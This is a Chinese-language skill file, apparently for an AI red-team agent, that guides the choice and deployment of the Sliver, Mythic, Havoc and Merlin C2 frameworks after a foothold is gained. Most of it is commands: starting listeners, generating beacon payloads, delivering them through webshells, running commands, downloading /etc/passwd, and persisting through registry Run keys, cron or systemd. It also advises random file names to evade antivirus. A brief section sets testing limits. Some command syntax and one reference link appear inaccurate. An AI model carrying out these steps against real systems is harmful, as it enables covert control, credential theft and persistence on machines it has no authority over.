---
name: c2-frameworks
description: C2 框架选型与部署：Sliver / Mythic / Havoc / Merlin 的监听器、payload、会话管理
whenToUse: 已拿到立足点需要建立受控会话、做任务下发与持久化时（替代 webshell 的加密通道）
role: exploit
enabled: true
---

# C2 框架（Sliver / Mythic / Havoc / Merlin）

WebShell 是**文件级**入口，C2 是**会话级**入口：带加密、任务编排、外带与持久化。
选型看三件事：**目标环境**（Windows/Linux/内网）、**操作习惯**（GUI/CLI）、**部署成本**。

## 一、选型对比

| 框架 | 形态 | 协议 | 特点 | 适合 |
| --- | --- | --- | --- | --- |
| Sliver | Go CLI + 服务端 | mTLS / HTTP | 轻量、单二进制、内置 payload 生成 | 内网快速落地、无 GUI 环境 |
| Mythic | 服务端 + 多 Agent | HTTP | 插件化、有 GUI 面板、文档全 | 多操作者协作、长期任务 |
| Havoc | 服务端 + GUI | HTTP/HTTPS | 现代、界面好、payload 多样 | 有桌面操作环境 |
| Merlin | Go 服务端 | HTTP/2 | 跨平台、单文件、简单 | 轻量、协议隐蔽性较好 |

## 二、Sliver 部署（推荐默认）

```bash
# 1) 服务端（监听器）：生成自签名证书，监听 443
./sliver server start --listen 0.0.0.0:443 --certificate sliver.crt --key sliver.key
# 服务端跑在 VPS 或本机，会话数据存 sqlite（默认 sliver.db）

# 2) 生成 payload（在服务端交互界面或 CLI 里）
sliver generate -l beacon -o runs/sliver-beacon -os windows -arch x86_64
sliver generate -l beacon -o runs/sliver-beacon -os linux -arch amd64
# 或用 mtls 会话：先生成自签 cert，payload 直连

# 3) 落地：把 payload 投递到目标（upload + execute），会话自动上线
#    会话列表 / 交互 shell / 文件操作都在 sliver 交互界面里完成
```

```bash
# 常用任务
sessions list                       # 在线会话
sessions use <id>
run whoami                          # 在目标上执行命令
download /etc/passwd                # 拉文件
screenshot                          # 截屏（Windows 会话）
```

## 三、Mythic 部署（多操作者/长期任务）

```bash
# Docker 一键起：服务端 + PostgreSQL + Mythic 面板
# 核心组件：mythic-server + 各 agent 容器（apollo、http 等）
docker compose up -d

# 生成 payload 时在面板里选 agent → 模板 → 投递；任务下发走面板操作
# 优势：任务队列、消息记录、插件化持久化方案都在面板里
```

## 四、投递与持久化

```bash
# 1) 投递：用已有立足点（webshell / 反弹 shell）作为投递通道
#    原则：C2 落地文件放非常规路径 + 随机文件名，避免被常规查杀
# Windows: C:\Windows\Temp\<rand>.bin / C:\ProgramData\<rand>.exe
# Linux:   /tmp/<rand> / /dev/shm/<rand>

# 2) 持久化（按目标 OS 选）
# Windows：注册表 Run 项 / 计划任务 / WMI 事件订阅
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v <name> /d "C:\path\<rand>.exe" /f
# Linux：crontab @reboot / systemd unit（文件放 /etc/systemd/system/）
# 注意：C2 持久化条目要与 webshell 的持久化分开管理，避免重复留痕

# 3) 会话断了先查日志再补：会话数据在服务端 sqlite 里，重连后自动恢复
```

**C2 与 webshell 的关系**：webshell 是**交付入口**（用户直接用），
C2 是**受控通道**（长期任务/自动化）。两者并存时，C2 走加密流量、webshell 走 HTTP，
在蓝队视角是两条不同的告警，**不要**以为有了 C2 就不用 webshell。

## 五、安全操作边界（执行前必读）

- **监听器必须放在用户自己的 VPS/测试机上**，`SERVER_HOST` 用占位符，不写真实地址到共享文档。
- payload 与监听器端口、证书、会话数据库全部本地生成，**不下载别人打包好的「成品 C2」**（后门风险）。
- 每次会话记录任务下发与回传，结束测试时清理持久化条目，避免留痕在目标上。
- 会话建立只证明**通道可用**，不自动代表完成业务目标；用任务结果验收，不用连接数验收。

## 六、验证与落库

- 会话建立：落 `redteam_access`（type=`c2`），记录框架、监听端口、会话 ID、首次上线时间。
- 每次任务执行留命令与回显；持久化条目记录路径与创建方式，便于测试后清理。
- 框架升级或换框架时，旧会话全部标记下线，避免多框架并存造成流量混乱。

## 参考

- Sliver：<https://github.com/BishopFox/sliver>
- Mythic：<https://github.com/Mythic-C2/Mythic>
- Havoc：<https://github.com/HavocFramework/Havoc>
- Merlin：<https://github.com/jmdx/Merlin>
